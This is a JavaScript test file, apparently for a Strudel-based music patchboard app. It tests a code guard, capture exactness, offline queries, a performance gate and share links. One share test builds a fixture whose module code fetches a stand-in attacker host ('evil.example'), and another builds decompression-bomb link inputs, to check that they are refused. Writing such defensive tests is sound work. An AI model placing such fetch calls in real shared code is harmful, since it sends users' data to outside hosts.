  check('Guard: ordinary and dense-but-sensible patterns are still accepted (a drum line with *16 parts, euclid, a long weighted melody, ranges)', ['$: s("bd*16 hh*16 sd*16")', '$: s("bd(5,8)*4").euclid(5, 8)', '$: n("0 .. 7")', '$: s("hh*16").fast(4).chop(8)', '$: note("c3@125 ~@66 e3@125 ~@250 g3@125 ~@188").slow(4)'].every((c) => gc(c) === null) && ex('bd*16 hh*16 sd*16') === 48 && ex('[a b]*3 c') === 7 && ex('[bd*1000]*1000') === 1000000);
}


// ---------- handoff 0003: exactness, admission, tempo context, state, the gate's evidence ----------
{
  const { queryEvents, bindPlayerClock } = await import('../src/snapshot.js');
  const { recordToTake } = await import('../src/events.js');
  const { takeToCode } = await import('../src/takecode.js');
  const { guardCode: gc, expandedSize: ex } = await import('../src/guard.js');
  const conv = async (code) => recordToTake(await queryEvents(code, { to: 1 }));
  const clip = await conv('$: note(60).clip(.13)'), cents = await conv('$: note(60.004)'), vel = await conv('$: note(60).velocity(.333)'), twin = await conv('$: stack(note(60),note(60))'), fq = await conv('$: note(60).freq(440)'), plain = await conv('$: note("c3 e3 g3 b3")');
  check('0003 F1: an end the writer must move (clip .13 gives 0.52 beat, written as 0.5) is not called exact', !clip.report.exactNotes && !clip.report.lossless && clip.report.emitted.changed === 1 && /~@7/.test(takeToCode(clip.take).code));
  check('0003 F2: a pitch off by a hair, a velocity rounded to two places, two identical notes written as one, and a freq control over the note are none of them "exact"', !cents.report.exactNotes && cents.report.detuned === 1 && !vel.report.exactNotes && vel.report.dynamicsChanged === 1 && !twin.report.exactNotes && twin.report.emitted.merged === 1 && !fq.report.exactNotes && fq.report.pitchOverridden === 1);
  check('0003 F2: a plain melody on the grid is still exact and lossless (the report did not become a blanket "no")', plain.report.exactNotes && plain.report.lossless && plain.report.emitted.changed === 0 && plain.report.emitted.extra === 0);
  const refused = ['$: s("bd").fast(1000*1000)', '$: s("bd").fast(-1000000)', '$: s("bd").fast("1000000")', '$: s("bd").fastGap(1000000)', '$: s("bd").euclidLegatoRot(1000000,1000000,0)', '$: s(`bd*[1000000 1000000]`)', '$: s("bd(2,1000000000)")', '$: s("bd").fast(4096).fast(4096)', '$: s("bd*1000").ply(1000)'];
  check('0003 F3: the alternate forms of an absurd count are refused (a product, a negative, a string, another name, a bracketed rate, euclid steps, a chain that multiplies)', refused.every((c) => typeof gc(c) === 'string'));
  let deep; try { deep = gc('$: s("' + '['.repeat(10000) + 'bd' + ']'.repeat(10000) + '*2")'); } catch (e) { deep = 'threw ' + e.message; }
  check('0003 F3: absurd nesting is a refusal, not a crash; "bd*[30 30]" counts 30; echo(3,128,.5) (128 is a time, not a count) is accepted', typeof deep === 'string' && !/^threw/.test(deep) && ex('bd*[30 30]') === 30 && gc('$: s("sd").echo(3,128,.5)') === null && gc('$: s("bd*16").fast(2).ply(2)') === null);
  const loop = await queryEvents('setcpm(156/4)\n$: s("breaks").loopAt(2)', { to: 2 }), loop2 = await queryEvents('$: s("breaks").loopAt(2)', { to: 2 });
  check('0003 F4: a query reads the patch\'s own tempo like the player does (loopAt at 156 bpm gives speed .325, not the 120 bpm .25) and records the tempo it used', loop.events[0].controls.speed === 0.325 && loop.context.cps === 0.65 && loop2.events[0].controls.speed === 0.25 && loop2.context.cps === 0.5);
  const core = await import('@strudel/core'); bindPlayerClock(() => 1.5);
  await queryEvents('setcpm(30)\n$: note(60)', { to: 1 });
  const afterCps = core.getCps(); bindPlayerClock(null);
  const bad = await queryEvents('$: note(60)', { to: 1, context: { sliders: { a: 1, b: 'bad', c: null, d: NaN } } });
  check('0003 F5: after an offline query the player\'s clock hook is back (getCps is the player\'s 1.5, not the query\'s .5), and a Slider value that is not a finite number is neither used nor reported as applied', afterCps === 1.5 && JSON.stringify(bad.context.sliders) === '{"a":1}');
}

// ---------- handoff 0004: what an offline query leaves behind, silence at the end, the numbers the guard reads, the tap's peers ----------
{
  const { queryEvents, bindPlayerClock } = await import('../src/snapshot.js');
  const { recordToTake } = await import('../src/events.js');
  const { takeToCode } = await import('../src/takecode.js');
  const { guardCode: gc, expandedSize: ex } = await import('../src/guard.js');
  const core = await import('@strudel/core'), { transpiler } = await import('@strudel/transpiler');
  await queryEvents('$: note(60)', { to: 1 });   // builds the offline evaluator
  let clock = 5.91; const player = core.repl({ defaultOutput() {}, getTime: () => clock, transpiler, setInterval, clearInterval });
  bindPlayerClock(() => player.scheduler.cps, () => clock);
  const pat = await player.evaluate('setcpm(180/4)\n$: note("c3 e3").when("1",x=>x.cpm(30))', false), count = () => pat.queryArc(0, 3, { _cps: 0.75 }).filter((h) => h.hasOnset()).length;
  const before = count(); await queryEvents('setcpm(60/4)\n$: note(72)', { to: 1 }); const after = count(), t = core.getTime(); bindPlayerClock(null, null);
  check('0004 F1: an offline query leaves an existing player pattern as it was (a lazy cpm inside when() still reads the player\'s tempo) and the player\'s time source', before === 4 && after === 4 && t === 5.91);
  const src = await queryEvents('$: note("c3 ~").slow(2)', { to: 2 }), conv = recordToTake(src), written = takeToCode(conv.take).code, back = await queryEvents(written, { to: 2 });
  check('0004 F2: a rest at the end of a capture is kept (the written loop is as long as the span, and replaying it over the span gives the same attacks)', conv.report.exactNotes && back.events.length === 1 && conv.take.length === 8 && src.events.length === 1);
  const rest = recordToTake(await queryEvents('$: note("c3 ~ ~ ~").slow(4)', { to: 4 })), half = recordToTake(await queryEvents('$: note("c3 e3")', { from: 0, to: 2.5 }));
  check('0004 F2: a long rest keeps its bars, and a span that is not whole bars is reported (the written loop is rounded up)', (await queryEvents(takeToCode(rest.take).code, { to: 4 })).events.length === 1 && half.report.spanPadded === 1 && !half.report.exactNotes);
  const bad = await Promise.all(['note(60).gain(false)', 'note(60).velocity(false)', 'note(60).clip("foo")'].map(async (c) => recordToTake(await queryEvents('$: ' + c, { to: 1 })).report));
  check('0004 F4: a gain, velocity or clip that is not a number is reported, not turned into a default and called exact', bad.every((r) => !r.exactNotes && !r.lossless && r.badValues === 1));
  const refused = ['$: s("bd").fast(1/(1-.999999))', '$: s("bd").fast(1/(1-1))', '$: s("bd*1e6")', '$: s("bd*{1000000 1000000}")'];
  check('0004 F3: a divisor is evaluated (not bounded by its operands), and scientific and curly-brace rates are read like the mini notation does', refused.every((c) => typeof gc(c) === 'string') && gc('$: s("bd").fast(5000-4999)') === null && ex('bd*1e2') === 100 && ex('bd*{20 20}') === 20);
}
{
  const { makeNode, emptyGraph } = await import('../src/graph.js'), { cleanParams } = await import('../src/validate.js'), { compileTap } = await import('../src/compile.js');
  const build = (fn) => { const g = emptyGraph(); g.groups = []; const mk = (type, p = {}) => { const n = makeNode(type, 0, 0, cleanParams(type, { ...makeNode(type, 0, 0).params, ...p })); g.nodes.push(n); return n; }; const wire = (a, b) => g.wires.push({ id: 'w' + g.wires.length, from: { node: a.id, port: 'out' }, to: { node: b.id, port: 'in' } }); const out = mk('output'); return fn({ g, mk, wire, out }); };
  const shared = (fn) => build((c) => { const tapId = fn(c); return compileTap(c.g, tapId).outside.sharedOrbit; });
  const mine = ({ mk, wire, out }) => { const s = mk('synth'), o = mk('orbit', { n: 2 }); wire(s, o); wire(o, out); return o.id; };
  check('0004 F7: another part set to the same orbit by a code module is named; one whose later Orbit module changes it, one with a muted source, and one that only mentions the orbit in a comment are not', JSON.stringify(shared((c) => { const id = mine(c), p = c.mk('codesource', { code: 's("bd").room(1).orbit(2)' }); c.wire(p, c.out); return id; })) === '[2]'
    && JSON.stringify(shared((c) => { const id = mine(c), s = c.mk('sample'), o2 = c.mk('orbit', { n: 2 }), o3 = c.mk('orbit', { n: 3 }); c.wire(s, o2); c.wire(o2, o3); c.wire(o3, c.out); return id; })) === '[]'
    && JSON.stringify(shared((c) => { const id = mine(c), s = c.mk('sample', {}), o2 = c.mk('orbit', { n: 2 }); s.muted = true; c.wire(s, o2); c.wire(o2, c.out); return id; })) === '[]'
    && JSON.stringify(shared((c) => { const id = mine(c), p = c.mk('codesource', { code: 's("bd").room(1) /* .orbit(2) */' }); c.wire(p, c.out); return id; })) === '[]');
}

// ---------- leftovers: the trigger hook, and the x-ray's scheduling against a stand-in page ----------
{
  const core = await import('@strudel/core'), { queryEvents } = await import('../src/snapshot.js'), { exclusive } = await import('../src/evallock.js');
  const mine = () => {}; core.setTriggerFunc(mine); await queryEvents('setcpm(30)\n$: note(60)', { to: 1 });
  check('Leftover: an offline query leaves the player\'s trigger hook as it was', core.getTriggerFunc() === mine);
  const { createXray } = await import('../src/xray.js'), { makeNode, emptyGraph } = await import('../src/graph.js'), { cleanParams } = await import('../src/validate.js');
  const g = emptyGraph(); g.groups = [];
  const mk = (type, p = {}) => { const n = makeNode(type, 0, 0, cleanParams(type, { ...makeNode(type, 0, 0).params, ...p })); g.nodes.push(n); return n; };
  const out = mk('output'), note = mk('notetext', { text: 'c4' }), syn = mk('synth');
  g.wires.push({ id: 'a', from: { node: note.id, port: 'out' }, to: { node: syn.id, port: 'in' } }, { id: 'b', from: { node: syn.id, port: 'out' }, to: { node: out.id, port: 'in' } });
  const made = []; let focused = null;
  const ctx = new Proxy({}, { get: () => () => {}, set: () => true });
  const h = (tag, props, ...kids) => { const el = { tag, props: props || {}, textContent: kids.filter((k) => typeof k === 'string').join(''), attrs: {}, style: {}, remove() {}, focus() { focused = el; }, setAttribute(k, v) { this.attrs[k] = v; }, getContext: () => ctx }; made.push(el); return el; };
  const saved = { document: globalThis.document, window: globalThis.window }, wait = (ms) => new Promise((r) => setTimeout(r, ms));
  globalThis.document = { hidden: false, body: { append() {} }, addEventListener() {}, removeEventListener() {}, dispatchEvent: () => true, contains: () => true, activeElement: null };
  globalThis.window = { innerWidth: 1000, devicePixelRatio: 1, addEventListener() {}, removeEventListener() {} };
  try {
    let playing = false; const anchor = { focus() { focused = anchor; } };
    const xr = createXray({ h, getGraph: () => g, isPlaying: () => playing });
    const text = (cls) => made.filter((e) => e.props.class === cls).map((e) => e.textContent).pop() || '';
    xr.open(note.id, anchor); await wait(600);
    const first = text('xr-line');
    let release; const held = exclusive(() => new Promise((r) => { release = r; }));   // the engine is busy: the x-ray's next question has to wait for its turn
    note.params.text = 'c5'; xr.update(); await wait(600);   // the question about c5 is waiting...
    note.params.text = 'e5'; xr.update();   // ...and the board changes again while it waits
    release(); await held; await wait(2500);
    const last = text('xr-line');
    check('X-ray (stand-in page): it reads the first state, and after edits made while a question waits for its turn it ends on the latest one, with no paused note', /c3|c4/.test(first) && /e5/.test(last) && !/c4|c5/.test(last) && text('xr-note xr-paused') === '');
    xr.close();
    check('X-ray (stand-in page): closing returns focus to the control that opened it', focused === anchor);
  } finally { globalThis.document = saved.document; globalThis.window = saved.window; if (saved.document === undefined) delete globalThis.document; if (saved.window === undefined) delete globalThis.window; }
}

// ---------- Grab: a stretch of what a module plays becomes a Take or a hit pattern ----------
{
  const { queryEvents } = await import('../src/snapshot.js'), { grabFrom, recordToHits } = await import('../src/grab.js'), { takeToCode } = await import('../src/takecode.js'), { onsets, num } = await import('../src/events.js'), { guardCode: gc } = await import('../src/guard.js');
  const src = '$: note("c3 e3 g3 b3 c4 e4 g4 b4").degradeBy(.5).s("sawtooth")';
  const a = await queryEvents(src, { from: 4, to: 8 }), b = await queryEvents(src, { from: 4, to: 8 }), gr = grabFrom(a, { bpm: 120, beatsPerBar: 4, grid: 24 });
  const sig = (r) => onsets(r).map((e) => `${e.at.join('/')}:${e.controls.note}`).join();
  check('Grab: asking again for the same cycles of a random chain gives the same notes (seeded by time), and the grab keeps them', sig(a) === sig(b) && gr.kind === 'notes' && gr.take.events.length === onsets(a).length && gr.take.events.length > 0 && gr.take.events.length < 32);
  const back = await queryEvents(takeToCode(gr.take, { grid: 24 }).code, { from: 0, to: 4 });
  const { midiOfControl: mo } = await import('../src/events.js');
  check('Grab: the Take written from cycles 4-8 plays the same notes at the same places over cycles 0-4', gr.takeReport.exactNotes && onsets(back).map((e) => num(e.at).toFixed(6) + ':' + mo(e.controls)).join() === onsets(a).map((e) => (num(e.at) - 4).toFixed(6) + ':' + mo(e.controls)).join());
  const dr = await queryEvents('$: stack(s("bd*2 [~ sd]").bank("RolandTR909"), s("hh*8").gain(.5), s("cp:3 ~ ~ ~"))', { from: 0, to: 2 }), gd = grabFrom(dr), key = (r) => r.events.map((e) => e.controls.s + (e.controls.n ? ':' + e.controls.n : '') + '@' + e.at.join('/')).sort().join();
  const hb = await queryEvents('$: ' + gd.hits.code, { from: 0, to: 2 });
  check('Grab: sample hits are all found, with their sound and sample number', gd.kind === 'hits' && gd.hits.report.hits === 24 && gd.hits.report.sounds.join() === 'RolandTR909 bd,RolandTR909 sd,cp:3,hh' && /\.bank\("RolandTR909"\)/.test(gd.hits.code));
  check('Grab: the hit pattern replays exactly (same sound and place for every hit) and the guard accepts it', key(hb) === key(dr) && gc('$: ' + gd.hits.code) === null && gd.hits.report.gainLost === 16 && gd.hits.report.controlsLost.includes('gain'));
  const mixed = grabFrom(await queryEvents('$: stack(note("c3 e3"), s("bd hh"))', { to: 1 })), none = grabFrom(await queryEvents('$: silence', { to: 2 }));
  check('Grab: a voice with notes and hits offers both, and silence says nothing plays', mixed.kind === 'mixed' && mixed.take.events.length === 2 && !mixed.hits.empty && none.kind === 'empty' && /Nothing plays/.test(none.line));
  const off = recordToHits(await queryEvents('$: s("bd ~ ~ bd")', { from: 0, to: 2.5 }));
  check('Grab: a span that is not whole cycles is reported (the written pattern is rounded up to whole cycles)', off.report.spanPadded === 1);
}

// ---------- Bake: a random chain frozen into a Take plays the same notes as the chain did over those cycles ----------
{
  const { makeNode, emptyGraph } = await import('../src/graph.js'), { cleanParams } = await import('../src/validate.js'), { compile, compileTap } = await import('../src/compile.js');
  const { queryEvents } = await import('../src/snapshot.js'), { grabFrom } = await import('../src/grab.js'), { onsets, num, midiOfControl } = await import('../src/events.js');
  const build = (src) => { const g = emptyGraph(); g.groups = []; const mk = (type, p = {}) => { const n = makeNode(type, 0, 0, cleanParams(type, { ...makeNode(type, 0, 0).params, ...p })); g.nodes.push(n); return n; }; const out = mk('output', { bpm: 120, beats: 4 }), s1 = src(mk), sy = mk('synth', { wave: 'triangle' });
    g.wires.push({ id: 'a', from: { node: s1.id, port: 'out' }, to: { node: sy.id, port: 'in' } }, { id: 'b', from: { node: sy.id, port: 'out' }, to: { node: out.id, port: 'in' } }); return { g, s1, sy, out }; };
  const { g, s1, sy, out } = build((mk) => mk('randnotes'));
  const rec = await queryEvents(compileTap(g, s1.id).code, { from: 0, to: 8 }), gr = grabFrom(rec, { bpm: 120, beatsPerBar: 4, grid: 24 });
  // the bake: a Take with the frozen notes takes the place of the random module on the cable
  const t = makeNode('take', 0, 0, cleanParams('take', { name: 'Baked 1', grid: 12, bpm: gr.take.bpm, beats: gr.take.beatsPerBar, events: gr.take.events, versions: [] }));
  g.nodes.push(t); for (const w of g.wires) if (w.from.node === s1.id) w.from.node = t.id;
  const after = await queryEvents(compile(g).code, { from: 0, to: 8 }), want = onsets(rec).map((e) => num(e.at).toFixed(4) + ':' + midiOfControl(e.controls)).join(), got = onsets(after).map((e) => num(e.at).toFixed(4) + ':' + midiOfControl(e.controls)).join();
  check('Bake: a Random Notes module frozen into a Take (cycles 0-8) and plugged in its place plays the same notes at the same places over those cycles', gr.kind === 'notes' && gr.take.events.length > 0 && gr.takeReport.exactNotes && got === want);
}

// ---------- Share a board as a link (G1) ----------
{
  const { makeShareFragment, readShareFragment, describeBoard, SHARE_PREFIX, MAX_LINK_CHARS } = await import('../src/share.js'), { LESSONS } = await import('../src/starters.js'), { compile } = await import('../src/compile.js');
  const g = LESSONS.find((l) => l.id === 'song').graph(), made = await makeShareFragment(g);
  const back = made.fragment ? await readShareFragment(made.fragment) : { error: 'no fragment' };
  check('Share: a board packs into a link and reads back as the same board (same code), and the link holds only the graph (no settings, keys or saves)', made.fragment && made.fragment.startsWith(SHARE_PREFIX) && back.graph && compile(back.graph).code === compile(g).code && !/key|apiKey|secret/i.test(JSON.stringify({ v: 1, kind: 'patchboard-board', graph: back.graph }).replace(/"keyboard"|"key"\s*:\s*"?\w*/g, '')));
  {
    const { emptyGraph: eg, makeNode: mn, normalize: nz } = await import('../src/graph.js');
    const h = eg(), events = [{ t: 0, d: 1, n: 60, v: 0.8 }], t = mn('take', 0, 0, { events, versions: [{ at: 1, bpm: 120, beats: 4, len: 0, grid: 4, events }] }), o = mn('output', 0, 0, {});
    h.nodes.push(t, o); h.wires.push({ id: 'w1', from: { node: t.id, port: 'out' }, to: { node: o.id, port: 'in' } }); nz(h);
    const kept = JSON.stringify(h), r = await readShareFragment((await makeShareFragment(h)).fragment), rt = r.graph.nodes.find((n) => n.type === 'take');
    check('Share: a link leaves out a Take\'s earlier takes, keeps its notes and code, and does not change the board it was made from', rt.params.versions.length === 0 && rt.params.events.length === 1 && r.code === compile(h).code && JSON.stringify(h) === kept && t.params.versions.length === 1);
  }
  const { deflateRawSync } = await import('node:zlib');
  const enc = (obj) => SHARE_PREFIX + Buffer.from(deflateRawSync(Buffer.from(JSON.stringify(obj)))).toString('base64url');
  const bombs = [enc({ v: 1, kind: 'patchboard-board', graph: { v: 1, nodes: [], wires: [], pad: 'x'.repeat(4_000_000) } }), SHARE_PREFIX + 'not base64 !!', SHARE_PREFIX + 'AAAA', '#other=abc', enc({ v: 2, kind: 'patchboard-board', graph: {} }), enc({ v: 1, kind: 'patchboard-board', graph: { v: 1, nodes: [{ id: 'x', type: 'nonsense', x: 0, y: 0, params: {} }], wires: [] } })];
  const results = await Promise.all(bombs.map(readShareFragment));
  check('Share: an unpacking bomb, bad characters, junk, a wrong prefix, a wrong version and an unknown module are all refused with a message, never loaded', results.every((r) => typeof r.error === 'string' && !r.graph));
  const evil = { v: 1, nodes: [{ id: 'c1', type: 'codesource', x: 0, y: 0, params: { code: 'fetch("https://evil.example").then(console.log)' } }, { id: 'o1', type: 'output', x: 0, y: 0, params: {} }], wires: [{ id: 'w1', from: { node: 'c1', port: 'out' }, to: { node: 'o1', port: 'in' } }] };
  const ev = await readShareFragment(enc({ v: 1, kind: 'patchboard-board', graph: evil }));
  check('Share: unsafe code inside a shared board never reaches the player: it is left out of the compiled code, the link says so in its issues, and what would run passes the guard', ev.graph && !/fetch|evil/.test(ev.code) && ev.issues.some((m) => /left out/.test(m)));
  const d = describeBoard(back.graph, back.code);
  check('Share: the description gives plain counts (modules, cables) and any sample packs the code names', d.modules === g.nodes.length && d.cables === g.wires.length && Array.isArray(d.packs) && MAX_LINK_CHARS > 1000);
}

// ---------- Evidence labels ----------
{
  const { evidenceFor } = await import('../src/evidence.js'), { LESSONS } = await import('../src/starters.js');
  const good = await evidenceFor(LESSONS.find((l) => l.id === 'song').graph(), { cycles: 4 });
  check('Evidence: a lesson board gets the guard label and a read-back label that says what was replayed and on which engine, and a "not checked" line', good.ok && good.labels.some((l) => l.id === 'guard' && l.ok) && good.labels.some((l) => l.id === 'readback' && l.ok && /4 cycles/.test(l.text) && /@strudel\/web/.test(l.text) && /not a proof/.test(l.text)) && good.labels.some((l) => l.id === 'not-checked'));
}

// ---------- Form map ----------
{
  const { buildFormMap, voicesOf, describeMap, activityFromRecord } = await import('../src/formmap.js'), { makeNode, emptyGraph } = await import('../src/graph.js'), { cleanParams } = await import('../src/validate.js'), { LESSONS } = await import('../src/starters.js');
  const g = emptyGraph(); g.groups = [];
  const mk = (type, p = {}) => { const n = makeNode(type, 0, 0, cleanParams(type, { ...makeNode(type, 0, 0).params, ...p })); g.nodes.push(n); return n; };
  const out = mk('output'), cs = mk('codesource', { code: 'note("c3 e3 g3 b3").mask("<0 0 1 1>/2")' }), cd = mk('codesource', { code: 's("bd*4")' }), st = mk('stack');
  const wire = (a, b, port = 'in') => g.wires.push({ id: 'w' + g.wires.length, from: { node: a.id, port: 'out' }, to: { node: b.id, port } });
  wire(cs, st); wire(cd, st); wire(st, out);
  const vs = voicesOf(g), map = await buildFormMap(g, { from: 0, cycles: 16 });
  const mel = map.voices.find((v) => v.id === cs.id), dr = map.voices.find((v) => v.id === cd.id);
  check('Form map: the voices are found through a Stack, and a mask("<0 0 1 1>/2") voice plays in the second half of each 8 cycles only while a steady voice plays in every cycle', vs.length === 2 && mel && dr && mel.counts.join() === '0,0,0,0,4,4,4,4,0,0,0,0,4,4,4,4' && dr.counts.every((n) => n === 4) && mel.readCycles === 16);
  const text = describeMap(map);
  check('Form map: the words say which cycles each voice plays in (the text alternative of the picture)', /starts notes in cycles 5-8, 13-16/.test(text) && /starts notes in cycles 1-16/.test(text));
  const lesson = LESSONS.find((l) => l.id === 'song').graph(), m2 = await buildFormMap(lesson, { cycles: 8 });
  check('Form map: a real lesson board is read voice by voice with a count for every cycle', m2.voices.length >= 2 && m2.voices.every((v) => v.counts.length === 8) && m2.voices.some((v) => v.counts.some((n) => n > 0)));
  let cancelled = false; const part = await buildFormMap(g, { cycles: 64, cancelled: () => cancelled, onProgress: (d) => { if (d >= 2) cancelled = true; } });
  check('Form map: reading can be cancelled part way, and cycles not read are marked as not read', part.voices.some((v) => v.readCycles < 64));
}

// ---------- the playback gate fails closed (handoff 0002, finding 7) ----------
{
  const { judge, validateRuns } = await import('./perfjudge.mjs');
  const run = (o = {}) => ({ playingStart: true, playingEnd: true, audioAdvanced: true, loadOk: true, skipped: 0, underruns: 0, stalls: 0, longTasks: 0, longTaskMs: 0, longestMs: 0, cpuMsPerSec: 250, rafMsPerSec: 50, heapGrowthMB: 1, ...o });
  const base = { a: [run(), run()], b: [run()] }, ok = (res, load = '') => judge(res, base, 'base', { load, noMeta: true });
  check('Perf gate: runs as good as the baseline pass', ok({ a: [run(), run()], b: [run()] }).failed === 0);
  check('Perf gate: an empty result, a missing scenario and a scenario with no runs all fail (it cannot pass by measuring nothing)', ok({}).failed > 0 && ok({ a: [run()] }).failed > 0 && ok({ a: [], b: [run()] }).failed > 0);
  check('Perf gate: a rising counter fails (a skipped note, an underrun, a stall)', ok({ a: [run({ skipped: 1 })], b: [run()] }).failed === 1 && ok({ a: [run()], b: [run({ underruns: 2 })] }).failed === 1 && ok({ a: [run({ stalls: 1 })], b: [run()] }).failed === 1);
  check('Perf gate: a counter the browser could not give (null) is not read as zero: lost since the baseline fails, never measured is noted', ok({ a: [run({ underruns: null })], b: [run()] }).failed === 1 && judge({ a: [run({ underruns: null })] }, { a: [run({ underruns: null })] }, 'x', { noMeta: true }).failed === 0 && judge({ a: [run({ underruns: null })] }, { a: [run({ underruns: null })] }, 'x', { noMeta: true }).notes.length === 1);
  check('Perf gate: a run that was not playing at either end, or whose audio clock did not move, or whose load did not start, is no measurement', validateRuns({ a: [run({ playingStart: false })] }).length === 1 && validateRuns({ a: [run({ playingEnd: false })] }).length === 1 && validateRuns({ a: [run({ audioAdvanced: false })] }).length === 1 && validateRuns({ a: [run({ loadOk: false, loadError: 'no Instrument' })] }, { load: 'xray' }).length === 1 && validateRuns({ a: [run({ loadOk: true })] }, { load: 'xray' }).length === 0);
  const meta = (w, r = 1) => ({ window: w, repeat: r });
  check('0003 F7: a baseline that is missing or empty, a null/NaN/negative/string measurement, a clock that was not read, and a lost measured counter all fail', judge({ a: [run()] }, {}, 'x', { noMeta: true }).failed > 0 && judge({ a: [run()] }, undefined, 'x', { noMeta: true }).failed > 0 && validateRuns({ a: [run({ audioAdvanced: null })] }).length === 1 && validateRuns({ a: [{ playingStart: true, playingEnd: true }] }).length > 0 && validateRuns({ a: [run({ cpuMsPerSec: NaN })] }).length === 1 && validateRuns({ a: [run({ cpuMsPerSec: 'oops' })] }).length === 1 && validateRuns({ a: [run({ skipped: -1 })] }).length === 1 && validateRuns({ a: [run({ heapGrowthMB: -3 })] }).length === 0 && judge({ a: [run({ underruns: null })] }, { a: [run({ underruns: 0 }), run({ underruns: null })] }, 'x', { noMeta: true }).failed > 0);
  check('0003 F7: a baseline run that is itself invalid fails the comparison, and a scenario with no baseline entry fails', judge({ a: [run()] }, { a: [run({ playingStart: false })] }, 'x', { noMeta: true }).failed > 0 && judge({ a: [run()], z: [run()] }, { a: [run()] }, 'x', { noMeta: true }).failed > 0);
  check('0003 F8: a window that is not positive, a repeat that is not a whole number, or a different window from the baseline cannot pass', judge({ a: [run()] }, { a: [run()] }, 'x', { meta: { now: meta(-1), base: meta(8) } }).failed > 0 && judge({ a: [run()] }, { a: [run()] }, 'x', { meta: { now: meta(8, 1.5), base: meta(8) } }).failed > 0 && judge({ a: [run()] }, { a: [run()] }, 'x', { meta: { now: meta(4), base: meta(8) } }).failed > 0 && judge({ a: [run()] }, { a: [run()] }, 'x', { meta: { now: meta(8), base: meta(8) } }).failed === 0 && judge({ a: [run()] }, { a: [run()] }, 'x', { meta: { now: {}, base: meta(8) } }).failed > 0);
  const mm = (n, b) => ({ now: { window: 8, repeat: n }, base: { window: 8, repeat: b } });
  check('0004 F5: a baseline saved with a load that failed to start is invalid evidence (it is checked against its own load), and a missing options object fails', judge({ a: [run()] }, { a: [run({ loadOk: false, loadError: 'xray failed to open' })] }, 'x', { load: '', baseLoad: 'xray', meta: mm(1, 1) }).failed > 0 && judge({ a: [run()] }, { a: [run()] }, 'x').failed > 0 && judge({ a: [run()] }, { a: [run()] }, 'x', { load: '', baseLoad: '', meta: mm(1, 1) }).failed === 0);
  check('0004 F5: run counts must match what each file declares, fewer repeats cannot stand against more, a null skipped/stalls counter is no evidence, and a null run is a failure line, not a crash', judge({ a: [run()] }, { a: [run()] }, 'x', { meta: { now: { window: 8, repeat: 5 }, base: { window: 8, repeat: 5 } } }).failed > 0 && judge({ a: [run()] }, { a: [run(), run()] }, 'x', { meta: mm(1, 2) }).failed > 0 && validateRuns({ a: [run({ skipped: null })] }).length === 1 && validateRuns({ a: [run({ stalls: null })] }).length === 1 && validateRuns({ a: [run({ underruns: null })] }).length === 0 && (() => { try { return judge({ a: [null] }, { a: [run()] }, 'x', { meta: mm(1, 1) }).failed > 0; } catch { return false; } })());
  check('Perf gate: a cost more than 25% worse (plus the allowance) fails, a small one does not', ok({ a: [run({ cpuMsPerSec: 400 })], b: [run()] }).failed === 1 && ok({ a: [run({ cpuMsPerSec: 280 })], b: [run()] }).failed === 0 && ok({ a: [run({ longTaskMs: 200 })], b: [run()] }).failed === 1);
}


// ---------- the Feature test: what each group must do, not just that it makes events (handoff 0002, finding 10) ----------
{
  const { readFileSync } = await import('node:fs');
  const { compileTap } = await import('../src/compile.js');
  const { wiresInto: wi } = await import('../src/graph.js');
  const { recordFromHaps, num, onsets, midiExact } = await import('../src/events.js');
  const { validateShape: vShape } = await import('../src/graph.js'), g = vShape(JSON.parse(readFileSync(new URL('../tools/test-board.patchboard.json', import.meta.url), 'utf8'))), out = g.nodes.find((n) => n.type === 'output');
  const wasMuted = new Map(g.nodes.map((n) => [n.id, n.muted]));
  const headOf = (gr) => wi(g, out.id, 'in').find((w) => gr.nodes.includes(w.from.node)).from.node;
  const evsOf = async (i, to = 4) => { g.nodes.forEach((n) => { n.muted = false; }); const code = compileTap(g, headOf(g.groups[i])).code; g.nodes.forEach((n) => { n.muted = wasMuted.get(n.id); }); return onsets(recordFromHaps((await evaluate(code, false)).queryArc(0, to), { from: 0, to, code })); };
  const cyc = (evs, k) => evs.filter((e) => Math.floor(num(e.at) + 1e-9) === k);
  const midi = (c) => (typeof c.note === 'number' ? c.note : { c3: 48, d3: 50, e3: 52, g3: 55, b3: 59, c4: 60, d4: 62, e4: 64, g4: 67, g2: 43, b4: 71 }[c.note]);
  const names = (evs) => evs.map((e) => e.controls.note);
  const e0 = await evsOf(0);   // 1 Mask + When: 8 notes, mask 1 0 1 1 keeps 6, when(<0 0 0 1>, rev) reverses cycle 4
  check('Feature test 1: the mask silences two of the eight notes in each cycle, and the 4th cycle (When) is the 1st cycle played backwards', cyc(e0, 0).length === 6 && cyc(e0, 3).length === 6 && cyc(e0, 1).length === 6 && JSON.stringify(names(cyc(e0, 0))) === JSON.stringify(names(cyc(e0, 3)).slice().reverse()) && JSON.stringify(names(cyc(e0, 0))) === JSON.stringify(names(cyc(e0, 1))));
  const e1 = await evsOf(1);   // 2 Iter: c4 d4 e4 g4 starting one step later each cycle
  check('Feature test 2: Iter starts the four-note tune one step further along each cycle (c d e g, d e g c, e g c d, g c d e)', [0, 1, 2, 3].every((k) => names(cyc(e1, k)).join() === ['c4,d4,e4,g4', 'd4,e4,g4,c4', 'e4,g4,c4,d4', 'g4,c4,d4,e4'][k]));
  const e2 = await evsOf(2);   // 3 Add notes + Superimpose + Off: 4 notes x 2 x 2 = 16 a cycle, base moved by 0, 3, 7, 0
  const m1 = cyc(e2, 1).map((e) => midi(e.controls)).sort((a, b) => a - b);
  check('Feature test 3: each cycle plays 16 notes (the riff, an octave copy, and a shifted fifth-up copy of both), and cycle 2 is the riff plus 3 semitones', cyc(e2, 0).length === 16 && m1.length === 16 && [48, 55, 52, 48].map((x) => x + 3).every((x) => m1.includes(x)) && [48, 55, 52, 48].map((x) => x + 15).every((x) => m1.includes(x)) && [48, 55, 52, 48].map((x) => x + 10).every((x) => m1.includes(x)));
  const e3 = await evsOf(3);   // 4 Jux: pan 0 (forwards) and 1 (reversed copy)
  check('Feature test 4: Jux plays every note twice, once hard left and once hard right, and the right side is the reverse', e3.length === 24 && e3.filter((e) => e.controls.pan === 0).length === 12 && e3.filter((e) => e.controls.pan === 1).length === 12 && JSON.stringify(names(cyc(e3, 0).filter((e) => e.controls.pan === 0))) === JSON.stringify(names(cyc(e3, 0).filter((e) => e.controls.pan === 1)).slice().reverse()));
  const e4 = await evsOf(4);   // 5 Loop at + Chop: one break over 2 cycles in 8 slices
